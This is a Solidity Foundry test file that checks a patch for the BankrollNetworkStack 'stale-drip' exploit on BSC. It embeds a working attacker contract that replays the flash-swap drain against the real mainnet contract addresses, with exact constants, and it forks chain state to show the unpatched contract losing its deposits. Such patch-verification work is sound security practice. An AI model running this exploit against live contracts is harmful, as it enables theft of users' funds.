// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the BankrollNetworkStack (June 2025, BSC) stale-drip exploit.
//
// The fix (patch/fix.diff): distribute() clamps the time-based drip to the pool it is
// drawn from, `if (profit > dividendBalance_) profit = dividendBalance_;`, so a long
// idle period can release at most the whole dividendBalance_ into profitPerShare_ and
// never credits dividends that are not backed by WBNB in the pool. The patched runtime
// in patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-06-BankrollNetwork_exp --match-path test/BankrollNetwork_patch.sol -vv

interface IWBNBp {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPairP {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IBankrollP {
    function donatePool(uint256 amount) external returns (uint256);
    function buy(uint256 amount) external returns (uint256);
    function sell(uint256 amount) external;
    function withdraw() external;
    function myTokens() external view returns (uint256);
    function myDividends() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function dividendsOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function dividendBalance_() external view returns (uint256);
    function lastPayout() external view returns (uint256);
}

IWBNBp constant WBNB = IWBNBp(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IPairP constant PAIR = IPairP(0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE);
IBankrollP constant BANKROLL = IBankrollP(0xAdEfb902CaB716B8043c5231ae9A50b8b4eE7c4e);

/// The DeFiHackLabs attack from test/BankrollNetwork_exp.sol (testExploit + pancakeCall),
/// moved into its own contract so it can run against both versions. Same calls, same
/// constants (it is also the Playground's synthetic exploit, BankrollNetworkDrain).
contract BankrollAttacker {
    uint256 constant BORROW_AMOUNT = 2_000 ether;
    uint256 constant TOP_UP = 94064984776383565540;
    uint256 constant REPAY_AMOUNT = 2005200000000000000000;

    uint256 public dividendsAfterBuy;

    function run() external {
        PAIR.swap(0, BORROW_AMOUNT, address(this), "0x3030");
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        WBNB.approve(address(BANKROLL), type(uint256).max);
        BANKROLL.donatePool(1000 ether);
        BANKROLL.buy(240 ether);
        dividendsAfterBuy = BANKROLL.myDividends();
        BANKROLL.sell(BANKROLL.myTokens());
        WBNB.transfer(address(BANKROLL), TOP_UP);
        BANKROLL.withdraw();
        WBNB.transfer(address(PAIR), REPAY_AMOUNT);
    }
}

contract BankrollNetworkPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xadefb902cab716b8043c5231ae9a50b8b4ee7c4e.hex";
    uint256 constant FORK_BLOCK = 51_715_418 - 1;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", FORK_BLOCK);
        vm.label(address(BANKROLL), "BankrollNetworkStack");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(PAIR), "WBNB/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(address(BANKROLL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched contract pays out unbacked dividends and is drained.
    function test_vulnerable_staleDripDrainsDeposits() public {
        uint256 poolBefore = WBNB.balanceOf(address(BANKROLL));
        BankrollAttacker attacker = new BankrollAttacker();
        attacker.run();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: contract WBNB before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker dividends after buy", attacker.dividendsAfterBuy(), 18);
        emit log_named_decimal_uint("vulnerable: attacker profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: contract WBNB after", WBNB.balanceOf(address(BANKROLL)), 18);
        assertGt(profit, 24 ether, "vulnerable contract should be drained");
        assertLt(WBNB.balanceOf(address(BANKROLL)), 0.001 ether, "user deposits gone");
    }

    /// The patched contract: the same attack cannot repay its flash swap, so it reverts
    /// and the contract keeps every wei of its deposits.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = WBNB.balanceOf(address(BANKROLL));
        uint256 dividendPoolBefore = BANKROLL.dividendBalance_();
        uint256 supplyBefore = BANKROLL.totalSupply();
        BankrollAttacker attacker = new BankrollAttacker();

        // Dry run with the final repayment skipped, to show where the attack stands.
        uint256 snap = vm.snapshotState();
        vm.mockCall(
            address(WBNB),
            abi.encodeWithSelector(IWBNBp.transfer.selector, address(PAIR), 2005200000000000000000),
            abi.encode(true)
        );
        // The pair's K check would still need the repayment; call the callback directly
        // with the borrowed WBNB instead of going through swap().
        deal(address(WBNB), address(attacker), 2_000 ether);
        attacker.pancakeCall(address(attacker), 0, 2_000 ether, "");
        uint256 dryBalance = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("patched: attacker dividends after buy", attacker.dividendsAfterBuy(), 18);
        emit log_named_decimal_uint("patched: attacker WBNB before repaying 2005.2", dryBalance, 18);
        assertLt(dryBalance, 2005.2 ether, "attacker cannot cover the flash-swap repayment");
        vm.revertToState(snap);
        vm.clearMockedCalls(); // mocks survive revertToState

        // The real attack, unchanged: it reverts on the repayment transfer (empty revert data).
        vm.expectRevert(bytes(""));
        attacker.run();

        assertEq(WBNB.balanceOf(address(attacker)), 0, "no profit");
        assertEq(WBNB.balanceOf(address(BANKROLL)), poolBefore, "deposits stay in the contract");
        assertEq(BANKROLL.dividendBalance_(), dividendPoolBefore, "dividend pool untouched");
        assertEq(BANKROLL.totalSupply(), supplyBefore, "no shares minted");
        emit log_named_decimal_uint("patched: contract WBNB after", WBNB.balanceOf(address(BANKROLL)), 18);
    }

    /// After the same 62.79-day idle period, the drip releases exactly the pool and no more:
    /// the dividends credited to all holders equal the WBNB that left dividendBalance_.
    function test_patched_staleDripReleasesAtMostThePool() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(WBNB), alice, 110 ether);
        vm.startPrank(alice);
        WBNB.approve(address(BANKROLL), type(uint256).max);
        BANKROLL.donatePool(100 ether);
        uint256 supplyBefore = BANKROLL.totalSupply();
        BANKROLL.buy(10 ether); // mints 9 shares, then distribute() runs on the stale clock
        vm.stopPrank();

        uint256 supply = BANKROLL.totalSupply();
        assertEq(supply, supplyBefore + 9 ether);
        assertEq(BANKROLL.dividendBalance_(), 0, "the whole pool was released");
        assertEq(BANKROLL.lastPayout(), block.timestamp);
        // Pool released = 100 donated + 0.8 of alice's 1 WBNB entry fee = 100.8 WBNB.
        // Alice's 9 shares get their pro-rata part of it, not more.
        uint256 aliceDivs = BANKROLL.dividendsOf(alice);
        uint256 expected = (uint256(100.8 ether) * 9 ether) / supply;
        emit log_named_decimal_uint("patched: total supply after buy", supply, 18);
        emit log_named_decimal_uint("patched: alice dividends", aliceDivs, 18);
        assertApproxEqAbs(aliceDivs, expected, 1e6, "pro-rata share of the released pool");
        assertLt(aliceDivs, 100.8 ether, "never more than the pool");
    }

    /// Normal operation is unchanged: a holder earns 2%/day of the pool pro rata, then sells
    /// and withdraws real WBNB.
    function test_patched_dailyDripAndWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(WBNB), alice, 100 ether);
        deal(address(WBNB), bob, 1 ether);
        vm.prank(bob);
        WBNB.approve(address(BANKROLL), type(uint256).max);

        vm.startPrank(alice);
        WBNB.approve(address(BANKROLL), type(uint256).max);
        BANKROLL.buy(100 ether); // 90 shares; the stale clock releases the 8 WBNB fee pool once
        vm.stopPrank();
        assertEq(BANKROLL.balanceOf(alice), 90 ether);

        // Refill the pool and let exactly one day pass.
        deal(address(WBNB), address(this), 50 ether);
        WBNB.approve(address(BANKROLL), type(uint256).max);
        BANKROLL.donatePool(50 ether);
        uint256 pool = BANKROLL.dividendBalance_();
        uint256 aliceBefore = BANKROLL.dividendsOf(alice);
        vm.warp(block.timestamp + 1 days);
        vm.prank(bob);
        BANKROLL.buy(1 ether); // triggers distribute()

        // One day at 2%/day: the drip is 2% of the pool (plus bob's 0.08 fee), not clamped.
        uint256 dayDrip = ((pool + 0.08 ether) * 2 / 100 / 1 days) * 1 days;
        assertEq(BANKROLL.dividendBalance_(), pool + 0.08 ether - dayDrip, "2% released");
        uint256 aliceGain = BANKROLL.dividendsOf(alice) - aliceBefore;
        emit log_named_decimal_uint("patched: one-day drip", dayDrip, 18);
        emit log_named_decimal_uint("patched: alice one-day dividends", aliceGain, 18);
        assertGt(aliceGain, 0);
        assertLt(aliceGain, dayDrip);

        // Alice exits: sell all, withdraw; she receives real WBNB.
        vm.startPrank(alice);
        BANKROLL.sell(90 ether);
        uint256 owed = BANKROLL.myDividends();
        BANKROLL.withdraw();
        vm.stopPrank();
        assertEq(WBNB.balanceOf(alice), owed, "withdraw pays the dividends");
        assertGt(owed, 81 ether, "sell credits 90% of the shares plus earned dividends");
        emit log_named_decimal_uint("patched: alice withdrew", owed, 18);
    }
}
